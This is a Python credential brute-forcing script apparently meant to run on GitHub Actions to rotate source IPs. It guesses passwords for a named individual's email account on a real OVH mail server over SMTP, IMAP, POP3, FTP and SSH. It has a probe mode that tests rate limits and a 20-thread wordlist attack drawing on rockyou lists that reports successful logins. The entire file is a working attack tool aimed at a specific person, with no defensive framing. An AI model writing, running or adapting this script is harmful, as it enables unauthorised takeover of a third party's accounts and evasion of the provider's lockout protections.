#!/usr/bin/env python3
# Runs ON GitHub Actions (fresh Azure IP each job).
import socket,ssl,time,base64,threading,sys,os,json
from collections import Counter
HOST="ssl0.ovh.net"
def MYIP():
    try:
        return __import__("urllib.request").request.urlopen("https://ifconfig.me/ip",timeout=10).read().decode().strip()
    except Exception:
        return "?"
PORTS=[465,587,22,21,993,995,25]
def rd(ss,timeout=15):
    b=b""
    while True:
        try: d=ss.recv(4096)
        except socket.timeout: break
        if not d: break
        b+=d
        lines=b.split(b"\r\n")
        if len(lines)>=2 and len(lines[-2])>=4 and lines[-2][3:4]==b' ': break
    return b
def one(method,user,pw,port,timeout=15):
    t0=time.time()
    try:
        if method=="465":
            s=socket.create_connection((HOST,465),timeout=10)
            ctx=ssl.create_default_context();ctx.check_hostname=False;ctx.verify_mode=ssl.CERT_NONE
            ss=ctx.wrap_socket(s,server_hostname=HOST);ss.settimeout(timeout)
            rd(ss); ss.sendall(b"EHLO x\r\n"); rd(ss)
            ss.sendall(b"AUTH LOGIN\r\n"); rd(ss)
            ss.sendall(base64.b64encode(user.encode())+b"\r\n"); rd(ss)
            ss.sendall(base64.b64encode(pw.encode())+b"\r\n"); r=rd(ss)
            ss.close()
            return ("SUCCESS" if b"235" in r else ("fail" if b"535" in r else "other:"+r.decode(errors='replace')[:50]),round(time.time()-t0,2))
        if method=="587":
            s=socket.create_connection((HOST,587),timeout=10); ss=s; ss.settimeout(timeout)
            rd(ss); ss.sendall(b"EHLO x\r\n"); eh=rd(ss)
            if b"STARTTLS" not in eh: return ("noStartTLS",round(time.time()-t0,2))
            ss.sendall(b"STARTTLS\r\n"); rd(ss)
            ctx=ssl.create_default_context();ctx.check_hostname=False;ctx.verify_mode=ssl.CERT_NONE
            ss=ctx.wrap_socket(ss,server_hostname=HOST);ss.settimeout(timeout)
            ss.sendall(b"EHLO x\r\n"); rd(ss); ss.sendall(b"AUTH LOGIN\r\n"); rd(ss)
            ss.sendall(base64.b64encode(user.encode())+b"\r\n"); rd(ss)
            ss.sendall(base64.b64encode(pw.encode())+b"\r\n"); r=rd(ss); ss.close()
            return ("SUCCESS" if b"235" in r else ("fail" if b"535" in r else "other:"+r.decode(errors='replace')[:50]),round(time.time()-t0,2))
        if method=="993":
            s=socket.create_connection((HOST,993),timeout=10)
            ctx=ssl.create_default_context();ctx.check_hostname=False;ctx.verify_mode=ssl.CERT_NONE
            ss=ctx.wrap_socket(s,server_hostname=HOST);ss.settimeout(timeout); rd(ss)
            ss.sendall(b"a1 LOGIN "+user.encode()+b" "+pw.encode()+b"\r\n"); r=rd(ss); ss.close()
            ok=b"a1 OK" in r
            return ("SUCCESS" if ok else ("fail" if b"a1 NO" in r or b"AUTHENTICATIONFAILED" in r else "other:"+r.decode(errors='replace')[:50]),round(time.time()-t0,2))
        if method=="995":
            s=socket.create_connection((HOST,995),timeout=10)
            ctx=ssl.create_default_context();ctx.check_hostname=False;ctx.verify_mode=ssl.CERT_NONE
            ss=ctx.wrap_socket(s,server_hostname=HOST);ss.settimeout(timeout); rd(ss)
            ss.sendall(b"USER "+user.encode()+b"\r\n"); rd(ss)
            ss.sendall(b"PASS "+pw.encode()+b"\r\n"); r=rd(ss); ss.close()
            ok=r.startswith(b"+OK")
            return ("SUCCESS" if ok else ("fail" if b"-ERR" in r else "other:"+r.decode(errors='replace')[:50]),round(time.time()-t0,2))
        if method=="21":
            s=socket.create_connection((HOST,21),timeout=10); s.settimeout(timeout); s.recv(256)
            s.sendall(b"USER "+user.encode()+b"\r\n"); s.recv(256)
            s.sendall(b"PASS "+pw.encode()+b"\r\n"); r=s.recv(256); s.close()
            ok=r.startswith(b"230")
            return ("SUCCESS" if ok else ("fail" if r.startswith(b"530") else "other:"+r.decode(errors='replace')[:50]),round(time.time()-t0,2))
        if method=="22":
            import paramiko
            c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                c.connect(HOST,22,username=user,password=pw,timeout=10,allow_agent=False,look_for_keys=False,banner_timeout=10)
                c.close(); return ("SUCCESS",round(time.time()-t0,2))
            except paramiko.AuthenticationException:
                return ("fail",round(time.time()-t0,2))
            except Exception as ex:
                return ("err:"+type(ex).__name__,round(time.time()-t0,2))
        if method=="25":
            s=socket.create_connection((HOST,25),timeout=10); ss=s; ss.settimeout(timeout)
            rd(ss); ss.sendall(b"EHLO x\r\n"); eh=rd(ss)
            if b"STARTTLS" in eh:
                ss.sendall(b"STARTTLS\r\n"); rd(ss)
                ctx=ssl.create_default_context();ctx.check_hostname=False;ctx.verify_mode=ssl.CERT_NONE
                ss=ctx.wrap_socket(ss,server_hostname=HOST);ss.settimeout(timeout); ss.sendall(b"EHLO x\r\n"); rd(ss)
            ss.sendall(b"AUTH LOGIN\r\n"); rd(ss)
            ss.sendall(base64.b64encode(user.encode())+b"\r\n"); rd(ss)
            ss.sendall(base64.b64encode(pw.encode())+b"\r\n"); r=rd(ss); ss.close()
            return ("SUCCESS" if b"235" in r else ("fail" if b"535" in r else "other:"+r.decode(errors='replace')[:50]),round(time.time()-t0,2))
    except Exception as ex:
        return ("err:"+type(ex).__name__,round(time.time()-t0,2))
    return ("skip",0)

def probe(n,ports,user):
    out={}
    lock=threading.Lock()
    def W(p):
        res=[one(str(p),user,"probe_%d_%d"%(p,i),p) for i in range(n)]
        with lock: out[p]=res
    ths=[threading.Thread(target=W,args=(p,)) for p in ports]
    t0=time.time()
    for t in ths:t.start()
    for t in ths:t.join()
    print("PROBE ELAPSED %.1fs IP=%s"%(time.time()-t0,MYIP()))
    for p in ports:
        res=out.get(p,[]); c=Counter(x[0].split(":")[0] if ":" in x[0] else x[0] for x in res)
        print(f"PORT {p}: {dict(c)} times={[x[1] for x in res][:12]}")

def bf(n,ports,user):
    # read wordlists committed in repo (i14596/wl_*.txt)
    wls=[]
    for f in ["i14596/wl_mangle.txt","i14596/wl_rockyou_top100k.txt"]:
        if os.path.exists(f):
            wls+=[l.rstrip("\n") for l in open(f,errors='replace') if l.strip()]
    seen=set(); pw=[]
    for p in wls:
        if p not in seen: seen.add(p); pw.append(p)
    jobs=[]
    for method in ports:
        for p in pw:
            jobs.append((str(method),p))
    # limit: interleave by method so each job tests a slice
    jobs=jobs[:n] if n else jobs
    print(f"BF IP={MYIP()} jobs={len(jobs)} user={user} methods={ports}")
    lock=threading.Lock(); res=[]; found=[None]
    def W():
        while True:
            with lock:
                if found[0] or not jobs: return
                m,p=jobs.pop(0)
            r,t=one(m,user,p,m)
            with lock:
                if r=="SUCCESS":
                    found[0]=(m,p); print("*** SUCCESS %s %s:%s"%(m,user,p),flush=True)
                elif r.startswith("other") or r.startswith("err"):
                    print("NOTE %s %s:%s => %s"%(m,user,p,r),flush=True)
    ths=[threading.Thread(target=W) for _ in range(20)]
    t0=time.time()
    for t in ths:t.start()
    for t in ths:t.join()
    print("BF DONE %.1fs found=%s"%(time.time()-t0,found[0]))

if __name__=="__main__":
    mode=sys.argv[1] if len(sys.argv)>1 else "probe"
    n=int(sys.argv[2]) if len(sys.argv)>2 and sys.argv[2] else 10
    ports=[x.strip() for x in (sys.argv[3] if len(sys.argv)>3 else "465,587,22,21,993,995,25").split(",")]
    user=sys.argv[4] if len(sys.argv)>4 else "epernelle@subsonic.fr"
    if mode=="probe": probe(n,ports,user)
    else: bf(n,ports,user)
